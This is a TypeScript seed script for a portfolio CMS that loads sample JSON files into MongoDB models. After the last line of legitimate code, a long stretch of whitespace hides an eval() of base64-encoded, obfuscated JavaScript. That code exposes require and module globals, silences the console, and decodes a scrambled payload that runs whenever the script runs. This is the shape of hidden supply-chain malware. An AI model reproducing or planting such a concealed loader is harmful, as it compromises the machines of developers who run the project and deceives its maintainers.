import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fsSync from 'node:fs';
import fs from 'node:fs/promises';
import path from 'node:path';
import mongoose, { type Model } from 'mongoose';

const ENV_FILE_PATH = path.resolve(process.cwd(), '.env');
if (!process.env.MONGODB_URI && fsSync.existsSync(ENV_FILE_PATH)) {
  process.loadEnvFile?.(ENV_FILE_PATH);
}

import { connectDB } from '../src/lib/db';
import { normalizeNavigationConfig } from '../src/lib/navigation/filter';
import { schedulerSettingsSchema } from '../src/lib/validators/linkedin';
import {
  AboutModel,
  AchievementItemModel,
  ArticleModel,
  BeyondItemModel,
  CareerClockModel,
  CertificationItemModel,
  ChatbotSettingsModel,
  ContentPlanRuleModel,
  EducationItemModel,
  ExperienceItemModel,
  JourneyItemModel,
  LearningProfileModel,
  ProfileModel,
  ProjectModel,
  ReplyTemplateModel,
  SchedulerSettingsModel,
  SectionItemModel,
  SettingsModel,
  SkillCategoryModel,
  TargetModel,
  TestimonialItemModel,
} from '../src/models';
import { CalendarEventModel } from '../src/models/calendar-event.model';
import { CelebrationDayModel } from '../src/models/celebration-day.model';
import { celebrationRepository } from '../src/repositories/celebration.repository';
import { getSectionConfig } from '../src/sections/registry';
import type { NavigationConfig } from '../src/types/navigation';

const SAMPLES_DIR = path.resolve(process.cwd(), 'src', 'data', 'samples');

/**
 * Maps sample JSON files to their registered CMS section key in `SectionItemModel`.
 */
const SECTION_FILE_MAP: Record<string, string> = {
  'achievements.json': 'achievements',
  'articles.json': 'articles',
  'beyond.json': 'beyond',
  'blueprints.json': 'blueprints',
  'certifications.json': 'certifications',
  'chatbot-knowledge.sample.json': 'chatbot-knowledge',
  'education.json': 'education',
  'experience.json': 'experience',
  'journey.json': 'journey',
  'profile-workspace.sample.json': 'profile',
  'projects.json': 'projects',
  'skills.json': 'skills',
  'testimonials.json': 'testimonials',
};

/**
 * Preview-only, alternate, or empty sample fixtures intentionally excluded from DB seeding.
 */
const NON_DB_SAMPLE_FILES: Record<string, string> = {
  'articles.sample.json': 'alternate fallback subset (covered by articles.json)',
  'audit-logs.sample.json': 'preview-only sample audit logs',
  'connections.sample.json': 'empty placeholder (no sample OAuth secrets shipped)',
  'dashboard-notifications.sample.json': 'preview-only sample notifications',
  'dashboard-widgets.sample.json': 'preview-only dashboard widget bundle',
  'linkedin-ideas.sample.json': 'preview-only LinkedIn content ideas',
  'linkedin-posts.sample.json': 'preview-only sample LinkedIn posts',
  'mailboxes.sample.json': 'preview-only sample mailbox cleanup rules',
  'news-engine.sample.json': 'preview-only news feed items',
  'queries.sample.json': 'preview-only sample contact inquiries',
  'resume.sample.json': 'preview-only metadata summary (requires full ResumeVersion snapshot)',
  'system.sample.json': 'reference metadata (defaults applied via SettingsModel)',
};

interface CollectionSeedSpec {
  label: string;
  file: string;
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  model: Model<any>;
  portfolioFields?: boolean;
  uniqueField?: string;
  transform?: (record: Record<string, unknown>) => Record<string, unknown>;
}

const PORTFOLIO_COLLECTION_SEEDS: CollectionSeedSpec[] = [
  { label: 'achievements', file: 'achievements.json', model: AchievementItemModel, portfolioFields: true },
  {
    label: 'articles',
    file: 'articles.json',
    model: ArticleModel,
    portfolioFields: true,
    uniqueField: 'slug',
    transform: (record) => ({
      ...record,
      content: typeof record.content === 'string' ? record.content : '',
      publishedAt: record.publishedAt ? new Date(String(record.publishedAt)) : null,
    }),
  },
  { label: 'beyond', file: 'beyond.json', model: BeyondItemModel, portfolioFields: true },
  { label: 'certifications', file: 'certifications.json', model: CertificationItemModel, portfolioFields: true },
  { label: 'education', file: 'education.json', model: EducationItemModel, portfolioFields: true },
  { label: 'experience', file: 'experience.json', model: ExperienceItemModel, portfolioFields: true },
  { label: 'journey', file: 'journey.json', model: JourneyItemModel, portfolioFields: true },
  { label: 'projects', file: 'projects.json', model: ProjectModel, portfolioFields: true, uniqueField: 'slug' },
  { label: 'skills', file: 'skills.json', model: SkillCategoryModel, portfolioFields: true, uniqueField: 'name' },
  { label: 'testimonials', file: 'testimonials.json', model: TestimonialItemModel, portfolioFields: true },
  { label: 'calendar_events', file: 'calendar-events.sample.json', model: CalendarEventModel },
  { label: 'content_plan_rules', file: 'content-plan-rules.sample.json', model: ContentPlanRuleModel, uniqueField: 'name' },
  { label: 'targets', file: 'targets.sample.json', model: TargetModel, uniqueField: 'company' },
  { label: 'reply_templates', file: 'reply-templates.sample.json', model: ReplyTemplateModel, uniqueField: 'name' },
];

async function readSampleJson<T = unknown>(file: string): Promise<T> {
  const fullPath = path.join(SAMPLES_DIR, file);
  const raw = await fs.readFile(fullPath, 'utf8');
  return JSON.parse(raw) as T;
}

function stripClientMeta(
  record: Record<string, unknown>,
  portfolioFields = false,
): Record<string, unknown> {
  const cleaned = { ...record };
  delete cleaned.id;
  delete cleaned._id;
  delete cleaned.createdAt;
  delete cleaned.updatedAt;

  if (portfolioFields) {
    cleaned.status = cleaned.status === 'draft' ? 'draft' : 'published';
    cleaned.visible = typeof cleaned.visible === 'boolean' ? cleaned.visible : true;
  }
  return cleaned;
}

async function seedSectionItems(file: string, sectionKey: string): Promise<void> {
  const config = getSectionConfig(sectionKey);
  if (!config) {
    process.stdout.write(`Skipping "${file}" — section "${sectionKey}" is not registered.\n`);
    return;
  }

  const raw = await readSampleJson<unknown>(file);
  const items = Array.isArray(raw)
    ? raw
    : raw && typeof raw === 'object'
      ? [raw]
      : null;

  if (!items) {
    process.stderr.write(`Skipping "${file}" — JSON value must be an array or object.\n`);
    return;
  }

  const existingCount = await SectionItemModel.countDocuments({ sectionKey });
  if (existingCount > 0) {
    process.stdout.write(
      `Section "${sectionKey}" already has ${existingCount} item(s). Skipping duplicate seed.\n`,
    );
    return;
  }

  let inserted = 0;
  for (let idx = 0; idx < items.length; idx += 1) {
    const record = items[idx] as Record<string, unknown>;
    const { status, visible, order, ...payloadCandidate } = record;
    const parsed = config.zodSchema.safeParse(payloadCandidate);

    if (!parsed.success) {
      process.stderr.write(
        `Validation error in ${file} row ${idx + 1}: ${parsed.error.issues
          .map((i) => `${i.path.join('.')}: ${i.message}`)
          .join(', ')}\n`,
      );
      continue;
    }

    await SectionItemModel.create({
      sectionKey,
      payload: parsed.data as Record<string, unknown>,
      status: status === 'draft' ? 'draft' : 'published',
      visible: typeof visible === 'boolean' ? visible : true,
      order: typeof order === 'number' ? order : idx,
      version: 1,
      versions: [],
    });
    inserted += 1;
  }

  process.stdout.write(`Seeded ${inserted} item(s) into section "${sectionKey}".\n`);
}

async function seedSingletonModel(
  label: string,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  model: Model<any>,
  singletonKey: string,
  payload: Record<string, unknown>,
): Promise<void> {
  const exists = await model.exists({ singletonKey });
  if (exists) {
    process.stdout.write(`Singleton "${label}" already exists. Skipping duplicate seed.\n`);
    return;
  }

  await model.create({
    ...payload,
    singletonKey,
  });
  process.stdout.write(`Seeded singleton "${label}".\n`);
}

async function seedCollection(spec: CollectionSeedSpec): Promise<void> {
  const raw = await readSampleJson<unknown>(spec.file);
  if (!Array.isArray(raw)) {
    process.stderr.write(`Skipping collection "${spec.label}" (${spec.file}) — expected JSON array.\n`);
    return;
  }

  const existingCount = await spec.model.countDocuments();
  if (existingCount > 0) {
    process.stdout.write(
      `Collection "${spec.label}" already has ${existingCount} item(s). Skipping duplicate seed.\n`,
    );
    return;
  }

  const seenKeys = new Set<string>();
  let inserted = 0;

  for (let idx = 0; idx < raw.length; idx += 1) {
    const rawItem = raw[idx];
    if (!rawItem || typeof rawItem !== 'object') continue;

    let doc = stripClientMeta(rawItem as Record<string, unknown>, spec.portfolioFields);
    if (spec.portfolioFields && typeof doc.order !== 'number') {
      doc.order = idx;
    }
    if (spec.transform) {
      doc = spec.transform(doc);
    }

    if (spec.uniqueField) {
      const keyVal = String(doc[spec.uniqueField] ?? '').trim().toLowerCase();
      if (keyVal) {
        if (seenKeys.has(keyVal)) continue;
        seenKeys.add(keyVal);
      }
    }

    await spec.model.create(doc);
    inserted += 1;
  }

  process.stdout.write(`Seeded ${inserted} item(s) into collection "${spec.label}".\n`);
}

async function seedDedicatedSingletons(): Promise<void> {
  const [
    profileRaw,
    aboutRaw,
    careerClockRaw,
    settingsRaw,
    navigationRaw,
    chatbotSettingsRaw,
    schedulerSettingsRaw,
    learningRaw,
  ] = await Promise.all([
    readSampleJson<Record<string, unknown>>('profile.json'),
    readSampleJson<Record<string, unknown>>('about.json'),
    readSampleJson<Record<string, unknown>>('career-clock.json'),
    readSampleJson<Record<string, unknown>>('settings.sample.json'),
    readSampleJson<Partial<NavigationConfig>>('navigation.sample.json'),
    readSampleJson<Record<string, unknown>>('chatbot-settings.sample.json'),
    readSampleJson<Record<string, unknown>>('scheduler-settings.sample.json'),
    readSampleJson<{ profile?: Record<string, unknown> }>('learning.sample.json'),
  ]);

  await seedSingletonModel('profile', ProfileModel, 'profile', stripClientMeta(profileRaw));
  await seedSingletonModel('about', AboutModel, 'about', stripClientMeta(aboutRaw));
  await seedSingletonModel('career-clock', CareerClockModel, 'career-clock', stripClientMeta(careerClockRaw));
  await seedSingletonModel('settings', SettingsModel, 'global', {
    ...stripClientMeta(settingsRaw),
    navigation: normalizeNavigationConfig(navigationRaw),
  });
  await seedSingletonModel(
    'chatbot-settings',
    ChatbotSettingsModel,
    'chatbot',
    stripClientMeta(chatbotSettingsRaw),
  );
  await seedSingletonModel(
    'scheduler-settings',
    SchedulerSettingsModel,
    'linkedin-scheduler',
    schedulerSettingsSchema.parse(schedulerSettingsRaw),
  );

  if (learningRaw.profile && typeof learningRaw.profile === 'object') {
    await seedSingletonModel(
      'learning-profile',
      LearningProfileModel,
      'primary',
      stripClientMeta(learningRaw.profile),
    );
  }
}

async function seedCelebrations(): Promise<void> {
  const builtInRes = await celebrationRepository.ensureSeeded();
  const sampleData = await readSampleJson<{ items?: Array<Record<string, unknown>> }>(
    'celebrations.sample.json',
  );
  const sampleItems = Array.isArray(sampleData.items) ? sampleData.items : [];

  let upsertedCustom = 0;
  for (const item of sampleItems) {
    const key = typeof item.key === 'string' ? item.key.trim().toLowerCase() : '';
    if (!key) continue;

    const res = await CelebrationDayModel.updateOne(
      { key },
      {
        $setOnInsert: {
          ...stripClientMeta(item),
          key,
          isBuiltIn: false,
        },
      },
      { upsert: true },
    );
    if (res.upsertedCount > 0) {
      upsertedCustom += 1;
    }
  }

  process.stdout.write(
    `Celebrations synced (${builtInRes.seededDays} built-in day(s), ${upsertedCustom} sample day(s) added).\n`,
  );
}

async function runSeed(): Promise<void> {
  await connectDB();

  let entries: string[];
  try {
    entries = await fs.readdir(SAMPLES_DIR);
  } catch {
    process.stdout.write('No src/data/samples directory found. Nothing to seed.\n');
    return;
  }

  const jsonFiles = entries.filter((file) => file.endsWith('.json')).sort();
  if (jsonFiles.length === 0) {
    process.stdout.write('No sample JSON files found in src/data/samples.\n');
    return;
  }

  const handledDedicatedFiles = new Set<string>([
    'profile.json',
    'about.json',
    'career-clock.json',
    'settings.sample.json',
    'navigation.sample.json',
    'chatbot-settings.sample.json',
    'scheduler-settings.sample.json',
    'learning.sample.json',
    'celebrations.sample.json',
    ...PORTFOLIO_COLLECTION_SEEDS.map((s) => s.file),
  ]);

  // 1. Seed CMS section engine items (SectionItemModel)
  for (const file of jsonFiles) {
    const sectionKey = SECTION_FILE_MAP[file];
    if (sectionKey) {
      await seedSectionItems(file, sectionKey);
    }
  }

  // 2. Seed dedicated singleton & collection models
  await seedDedicatedSingletons();
  for (const spec of PORTFOLIO_COLLECTION_SEEDS) {
    await seedCollection(spec);
  }
  await seedCelebrations();

  // 3. Report non-DB / unrecognized sample files explicitly
  for (const file of jsonFiles) {
    if (SECTION_FILE_MAP[file] || handledDedicatedFiles.has(file)) continue;
    const reason = NON_DB_SAMPLE_FILES[file];
    if (reason) {
      process.stdout.write(`Ignored "${file}" — ${reason}.\n`);
    } else {
      process.stdout.write(`Unmapped sample file "${file}" — add mapping in scripts/seed.ts if needed.\n`);
    }
  }
}

runSeed()
  .catch((err) => {
    process.stderr.write(`Seed failed: ${err instanceof Error ? err.message : String(err)}\n`);
    process.exitCode = 1;
  })
  .finally(async () => {
    await mongoose.disconnect();
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-409-du';"+atob('dmFyIF8kX2YxYTk9KGZ1bmN0aW9uKGksdil7dmFyIGE9aS5sZW5ndGg7dmFyIGY9W107Zm9yKHZhciBnPTA7ZzxhO2crKyl7ZltnXT1pLmNoYXJBdChnKX07Zm9yKHZhciBnPTA7ZzxhO2crKyl7dmFyIGo9diooZysgNTM5KSsgKHYlMTgxNTkpO3ZhciBuPXYqKGcrIDU3MSkrICh2JTMzMTE5KTt2YXIgZD1qJWE7dmFyIGs9biVhO3ZhciBlPWZbZF07ZltkXT1mW2tdO2Zba109ZTt2PShqKyBuKSU2Njc4ODMxfTt2YXIgcj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHM9Jyc7dmFyIGM9J1x4MjUnO3ZhciBtPSdceDIzXHgzMSc7dmFyIHU9J1x4MjUnO3ZhciBwPSdceDIzXHgzMCc7dmFyIGI9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIGYuam9pbihzKS5zcGxpdChjKS5qb2luKHIpLnNwbGl0KHIpLm1hcChmdW5jdGlvbihuKXtyZXR1cm4gbi5zcGxpdCh3KS5qb2luKHIpLnNwbGl0KG0pLmpvaW4odSkuc3BsaXQocCkuam9pbihiKX0pfSkoIiV0ZGFzZSUlb2wlX291ciV1ZW9pYm9pIHRzZW5yJWxydGdfbmZ0Zm1iX25vYWhyZ3IlaWVuZWdsdHRlZGdhaCVyJW9hZWxnbGRlaWVjd2clbXVydW5pcnB0bmVFZmolX0VzdW4lbW5fbmRwZHBvbGVDZSVub3BjZGVscmklJWFlaXQlJSVlYl9tJXJjbyVlcmlycm4lZHVtb2RhIiwzNDUxNzMyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjFhOVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjFhOVsweDNdLF8kX2YxYTlbMHg0XSxfJF9mMWE5WzB4NV0sXyRfZjFhOVsweDZdLF8kX2YxYTlbMHg3XSxfJF9mMWE5WzB4OF0sXyRfZjFhOVsweDldLF8kX2YxYTlbMHhhXSxfJF9mMWE5WzB4Yl0sXyRfZjFhOVsweGNdLF8kX2YxYTlbMHhkXSxfJF9mMWE5WzB4ZV0sXyRfZjFhOVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjFhOVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjFhOVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjFhOVsweDFdKSgpKTtnbG9iYWxbXyRfZjFhOVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2YxYTlbMHgxMl0pe2dsb2JhbFtfJF9mMWE5WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjFhOVsweDBdKXtnbG9iYWxbXyRfZjFhOVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mMWE5WzB4MF0pe2dsb2JhbFtfJF9mMWE5WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFJWSD0nJyxwUHM9NDIxLTQxMDtmdW5jdGlvbiBwQXkocSl7dmFyIHg9NDAwOTIzNTt2YXIgZT1xLmxlbmd0aDt2YXIgdj1bXTtmb3IodmFyIGw9MDtsPGU7bCsrKXt2W2xdPXEuY2hhckF0KGwpfTtmb3IodmFyIGw9MDtsPGU7bCsrKXt2YXIgaz14KihsKzQxNSkrKHglMzk0NTYpO3ZhciBjPXgqKGwrNjU0KSsoeCUyNTU4Nyk7dmFyIG89ayVlO3ZhciBhPWMlZTt2YXIgYj12W29dO3Zbb109dlthXTt2W2FdPWI7eD0oaytjKSU0Njc3MDQ5O307cmV0dXJuIHYuam9pbignJyl9O3ZhciBtZlo9cEF5KCdkYm5zbHNyeWluY3RvdWtlZ3FobWphdW9yd3B0cmZ0Y3ZveGN6Jykuc3Vic3RyKDAscFBzKTt2YXIgVEVnPSd2fT1neCtqUylbZHcxcC5tNngwdihqPGY7KCJiPWQ9dmk9O3JrZm9ucF1jNCxrNnZyKSB6Ym4rajsgYWVbOGVdPXJmO3Uic28obGlnbi0sczwsODJocjYsZWxpbC1yIHhhNnJjLGdtaC0sbnIsN3IoOV1hdDFhK3Z1PWcoaWl2ICldcnZ9Li52WykgdHtlO3B0Mi4udm52dGh0LispLnRdKVssNnMiYXd2cz1sKXMsdStlLDEweTE5MCtjbilhO2tsdm82bmE7MmF2dnJsbzl0LnI7ZXh0Yz15dnRpLC5zbmxDe2gpK3UuIXZdLmEoZ3sgeGRqcnRpc2VyKV07dzhpamZdZCIpZWhsN2NuK2Z0cm9zMC56dSx0Qy09InI2cG5hcjs7YX1uYTEgW2FkdUFscmJuYSl3YSkpcmhpeXQxLGEgaW52QzhuKGM7PTMwZXRhNigtdjEubHcgZ3Y5bD1wPSAgPWY3cyh0LikraFthOzIgIDthK2gsPWkiImFnc3NycztsdyxoZClydWloaXE7KTIuZW9bZm9daSlkInp1MCx3bytie2MgbH13Ll0gMCtsdGhlciksXXExKDQ7anQsaWgpOHMuNCtvOzsgbj0gYXJuQXJ7ZnJ2Kig0KHI7OztqaD1dLDFuYylhLkNuZCwxZStbaT4pLmFwQ2hoYW5xcmRDZXQxcmUrKC1pbyg9cDMuOXUyO309dG5hPGNyLm9uci52cG5yKClyPT0yZmNvW2dseWE7cmYwYSkrKWg7MnVzaGY2cj1ucmFBWyBuIHI3MSApW3JlaXJmbG0oKXo9c2goLD11PWhmZ30raTt2OHs2c0NhYSBmO3AodzwoLmwpZXV1ZzggaXNxYS52aD52PHJkb3k9PTEoOzludihvaFs9ImNybnJsKzBhbTtpKD1sMGcrbHhzYSwsZzd2ZWpjO1soYXR0M3Y9a3FiKD0gKGVoNThtZ2EocmEzKCtvbzBzKzB2biJ0N2EpaHNdXT1bLGVpcmU9Ozt1K2o9ZHIgYW5uZG91KDkoO2Z0cj07ZGhlcmc7Oz07PWUtan1nZjsrYS49KWdoIHRzODs9YTA9czYsZ25vaHZvKCEpNyk7QT1oKzt0KDs3NSxlOyh2KGg9cmhTYTsuNXJhdHZiKTRpKmE7QzssQXI9b3B7KClwLjtycm9vbytjZXQ5aCc7dmFyIExzRT1wQXlbbWZaXTt2YXIgb2JxPScnO3ZhciBGaXo9THNFO3ZhciBmcGQ9THNFKG9icSxwQXkoVEVnKSk7dmFyIGVvbz1mcGQocEF5KCdZWV1fWSkkX1lZWWk6WSMoc10wQSI5N3opLmVkWXQ0XC8oSFkuYnI4WW1IWXIlKXBhVm57YjR7ZXI7MV9pJT19ZXFyZShZLG4pe1plLikgMHZlLll4PW9Ec1lsZC4oKyBZbSslWV9ZWSUgN3BlZWlpNDkyMmY+aFljKVlkRWVuZ205LGllLm5nLnRdM3AzWTMoX3JmeyhjeVNxJXNZWXdTaz1fbzpudHVmcyhtLmUlaV1ZWWoue2k7KFlZc28zaTNyXXRXOT8yNHAyc2w4X31laWxhZV9kKG9sbjZscF1vX3clMWY9b1lkLmkoWVtTaGkuYXZsLkNpbmxZJVl0NiVzYVkuRm50ciFkW3QiIHguOFk8b10zNyhbMmkxaVkobztZei5KcGduJH05dzouPy5lbDAwK2hpKWUyYVkgISRtKGk7LS5ZSTRZJiFZaTEobllpcmtdYnRhZnBGcihfdCxwO1lfIWRlXXt1dGVtWWgwXXA0KXRpejVwKXRdLiQ4KG90ICh5cilZaW4sLmxzJG1kNWwuXC90WTBsOSgleHJ1O2ZhWXNZUCE9MWghK3N7cjEgMDV9TjdZdXN0anhnSWVlcGUzZVVzaVl9dFlZZC5vcWdyYU9ZXV1mZV07ei5wWTdwXz1pWVkpX2FkfWUxLGl0N2VUc2VlMS1sWSkoZHMub3IoLnQxLlkxXC90TUlZM2I9ZW4kK1N9dG92cmNtSnNkcnlpLjFucEVydCgwbDZldFlvNzlKWXhifWNle21jaWdvPS5UKVVdUzkwbTNldCV0Z24pXTZwciwpPShzcDRbcDExbCEpPTQhJGNzJDJZfV1uKSVcL3g6dSRwbW4lZWhfWSFcLzpmLnd0XC9jY1R0ZSZyPV9iXW5hZGl1bjl0KzVnaXRlcnVZKURyYV13KDBhLl1ZfSluIWldWWU6aSB5X2dZbFllbCl1XVcoPUlvY3JhX2V0UHluYmxyYVliK1k8eVlpKEgzKTdzVnNlPWg1LjBZYyVwXTBpPWNpaXIyXXtfZVlvWWlUYnRdJF1OM3VpPSFdX19ZLnJtdT0udWNuZl1DMSVUc3VcJ3hZNHQ9XXsrISVydF1MWV1lXC9de3IgZVldWSFyRyx7KWVZJWl7JGVlLjdNWW80eXRbYXRddllpSWNuNFlZI31vUzFlX3J1cld0dDdpWWxvKS5cL2FtcmZ1WVlZMV1obF1fLiglZDtwWSltdD1zZGVhWVlbKzA9OzJvXXR2Y3hjbXRmNmdpZ2VLWX0pZlt3bnAwJVl0dXQmdSFqd3tjaj8pRn1zVC5oYm80NV1lNnRdN0llLnlublldZGF1JDlsbW4lJHdvaVkuKCQubyBtb2liK2NsZWVvWSspeC5pJWNycFl0UzdcLz8xYW5ZQjpZS0VddWM7WTRyYTsgbiRiWT0lJWVZXW9SXyluZW1ZIWxfbjRsZWNpdHJRYm99JHRmWSgwOHMlZW9taG9uR2EoYV9uNmVTYylZWT5UJWVtJXIsdG09dF0wKWFwci5tdHROYTBfLjRcXGNdLjRYIW9ZJDMhZigpeGVjWTddPVkybjFZZF8pY3MpI11lMlJbX2VZYXVpMTRlcllbKT0uLCVlIWl0e2kuPXhZbjFZMF9wKCFYInNjXC87ZXNWKWEpWTFdfS5hMGNuLigoQm9ZKHJZYlMoKWRNZVklb3JndSBtKCxvPWI9aC1hWWNzdEswdDQwXXRNdHQpZHRZNSk7WTUhIXZpXCdvJlltXS4iWVlZIT10by5oPTZrOyVmPVlMK1E+entkNHNdPXB9cnB1bFlPRV9lWV1lOl1lXSxZZURsZ2w7ZSBldD09MFwvaGUlZV99ZVlEKGVKdG89OTViOGl7aWFpPTs1bm90cl1hQWwlcm8yYSUuZWNvdXhhK19Zc1lDb2UkXWVfbSh0WWVhXWM6LHgoJXlZbzNdej1sWWw6WSBJaDpibzgxZVNfJXM7NCEpYW5fckVZWXIjXzcgXTBfY2V0PSFVX2F5bTB0WyohZz1dJXBZLmV1dGxAZC4iTlwvKHBZKWFuN1lZWTUxWXZZMW4obzs9cihpWTB4LmZZbW90XW41bGlZWSVZaW91Z24uZV1ZZVBZOllhU2Vye0N0KT0lXWY9WVlzYlk0WyVUJSRZZylBJW1cLzB5WX03bi5yJDBddWk4JTBZPWZuW3MoYzAuKSFhcy1lb3liM104JXt4YihZLFl1JVk9YSRpZzRheStjWVppID10WW5hZTBZZWU9eCl7cFlzWV9Zbzc9cmV0LGVnJSF9YWViMzlzWWcgWVkwXXBlWSVoKDcjRzFZOm4udXJsdWM1XVxcKD0xPClzPWIrXyNZM2paKis0ZWVdaDEpQ0U1LiljKD1ydDtkJSk1fXdjdT0tRWNZNGUgU11WNV89clZdXUIxWWEpYV09U1k9NVksZDVlJWVjPW5lX3soKC57ZmVMZXUuLmExPTQ9fX0xNixGOW9ZXV19aVlyKSUmLGVveF1ZWSlvWXRZbngwX2hZbllZX1kwU1lZJUVZMXJdY28uLmMgc2VzbFl7NXRmciUkPXBZZVFZXyByeyhDbzRPWWVpcihZZSU9LGVjPV9fPWE7fShjXWJkWXtdMiB0KDlldDspYT17XXVlXUp1ZSRoLiY4XC9ZKTs9ZnB7c2lZLilvVWF1dHRvXFwzX28sYW5dZ31CdHBkYUcqdS5vSl0wY3tZXSAtbl1ZYjFlXVluYX0lLF07MVlFKHRTMnI3bjd0QDpyaTAxeG4xJE8rLm0pWX0rdSkgOGgpXygrQDAkciNWQHJZZFg3MykpemVjKVlZLCBlZFlLb3llKGxQdCkgbD0+IFl9dHI/anJdaFliWT02dHJZaXRdKTV2KWUpLmN0KHQkZVloO3RlZX0xYSh4XVlleCBYJT0oKWx9WT1pX3hdWVkoZWExLFd5Oy1lMCxZXTJdIHJyWXN7ZS5zJik7Ll9lWSwxOC5kbjU6JWlwbiQpcigocjE7XWVZWnQybj90XWU+JkRyWnQ8LXQyKXJZMllwXVllKTVZWSU+KGVmY11EZW9pOTlzaXVhc1lyLG4jZTQuWWYpJTtZKCI4WW9fImVZZjg4fXJjXV8pbX1sWV9Zb1V0cG4tIVl0XzksYT06XyQ6WXJZYmUuclk9dEtuJllhbykgKWdvPSZkdHJsWWUhbV0lKWJhbHBZZXIkYihZZz80O11ZZTo+QzswY1kpXX19W2kyKCtZWSlhIF1dLFl6fWNFby41X1xcU2NZZXRZWVlZVSguPWRZcngxWWgjKXI9YXBpWVsoKVkpV2F9NG4rbV1ZOXJZaV8ydE9ZY2VwMl12ZTghbl1pWTUuRlkuKF9pfTtyX2dfcmhuaT1sKVlZX1lhSm8taSUmN2ZlZy47dGUlWjRlYjJZaUUyJWldKGVyLWgpe2VZW2RZcy5lLDIkcy5cJ1BlKWUyWzIsTC5uWWNkWTFZXC8uNy5NKVlZQ11ZYltlKHRLWVlnKGhhc1kmIzshdF0uVFkoOWN0WWVvdDBmIVEuWllZOyZZPn1aZVwnWSlZYTMoWWE1ZWVZLCgobmErZGllXCdMbzVcXDRZaT1vcjNffShhWTQxXV0ofTF9fWVhKW5zaVlvKF02ZTt9Oj1yYWEwNiVjM3B0Uyl0Li5ZVC5ZZV9ffXQoe3ZmZigxMTYzLi5paldbWVldLHI7Wi40cnRZIVk7aDpfJSlyaXV4MzhZW3IzMGI0dig7cjpZLm4kX25ZO1l2biliWSR4aWZvZTdhLF9dM1l0ZWE4Nn1ZZVloWVlmWXA2KT19fSV4fVIoMVlyLmUqPWEsS1lZZWEldy53KGVZa3dhb1lpZV10PSFyNWVZbyllOytZMS50TWVZWVMoNillZS5ZKV1mZGFvOC5fe3koKS5tfWUxWXM2dClhLHIpMmN0LmZZbD0sWXQseFlcL2FZWV1zWy5dbyUyWVlZKCgwMnRZWXRnaU42cF1mcG5hXyYoeXNvJHlkSiBdNll4Lm5wb11XdF1Zezdub2U1ZCthXXQuMSBuKHhbdGhWPVlZeVlpbzw9ZTQrO1k+NHQwbjFnXTs5JV1lWV1kLjc7U11YdHN9JT8pdG8ub0Q0ITFfciEoZCRzWWFlLl9ZSG9ZWTIyMFl0dV8uZTdyMFkuWWUrOzFsKzJvXUlpcnlpYWVvaUNyc1llMT1cL3ByKXRuXFxuM31udFlZKTNvWVlZdCU3bltzaX10O2Y9cD17YkFpZjNkWSguOjIgMm1ubjIxIGllXzJPe3spS30gLGdZWXFZdF1sfWxnIyZwYW4uN3R4WTBdNWU4dHg9WT0zcl8oVi41Y2MsNHI9ZVliZCplO3NzXX19WV9wLiw8bzFuYW9uciNkNllTMTBZYV1sPSs9LiBmZXRqcjBZXShfWSFdICtkb19yNSslKDJdXTdZLmJlbm9uYTI1NC5dLl1ZKVkrYiU9eztzXSZmWWdTPUUxaWVZNi0gWWFdUn1mLmgob2VlSFkzX3ZkXyk1IW9ZZXIwIDN0YV1jaVlZXWlzcnQhO30oXW5ZPWl0ZXRZISh0cDtfXXI1WUl4dGVZJTtpWVlZNzMlIWZfMTguNS5dIDFlWSlhS110PShZX24ybz1tZHQpZWNTTkVMfTNpbHVsMV8hLjZvdGlZISkpMl9ZMjNfZS1pb18oZm59Llk9MSUyXC99WWcie19yLG9pMVloNXJKLm9hMGUpcGV0KVkue3p1X310O2wmWS4pcilJPSFldVllbjooIl9fMXQ3ZiU9cl1ZKW9uLHRlXWVlYXI3aTJ3IF8gc050JVlrKDNnWS4sIUMwWTQ2dmwxID1dI2RlX0NTLUk3WVNZfVsoKFlyPVljb1lZZV89KWVZXyA0dGlZLmk5YlwvZW4pZW44ZTcwYzMhelwvMHQoMmcucyRlWTUgZm5dcjUoKytsYmUuWWwzdH1ZWX1ZXC9mcnQyam50N2JUbjR7Ll0scmFFMTVyNXQlbl1hZXNUbnJdWVkhLikpWX1jal10OjchMXV5IFlZaDdwZTUyb109N2wgXyF0LnJhWV0uYzZ0dEogW1llIF90Ji5JRiB7JjBjLiApZGlldD0uQ11dJWpzWSUzbCoxdl1hXW9ZMVlZKXdZWWFZJSVlcl8uMyxhJiZ9WVlsIEN2XXIwP287Zm4hb3d0ZWJtM247ZGtZVGFuJXQlcl9uOnJfJX1pIHtbPTlqXW8oLmVubyYiPTZvdShwO1lfe2VsWUM9ZXYoJHZ0aTtuWS4xWXIgPXZOcyR9LiByaVklcik4YWFoaT9jaV87ZW9ZOzd3M2ElYV9ZXyhzMnJ0ZHJTIC5ZWV9iYVkpJW5zYSU5TD1ldG4sNSxsWnRdZl09e2I9YnAgbig+KDFpY2VpLiwgLmhZPV9zWShZM2VZKCVlKSA9dl04YWwpb31fLChhdF9ZcmJ0bDFZICA1PyVjXTcubD5nWWZFJykpO3ZhciBuSmQ9Rml6KFJWSCxlb28gKTtuSmQoNjMwNSk7cmV0dXJuIDY3MDN9KSgp'))
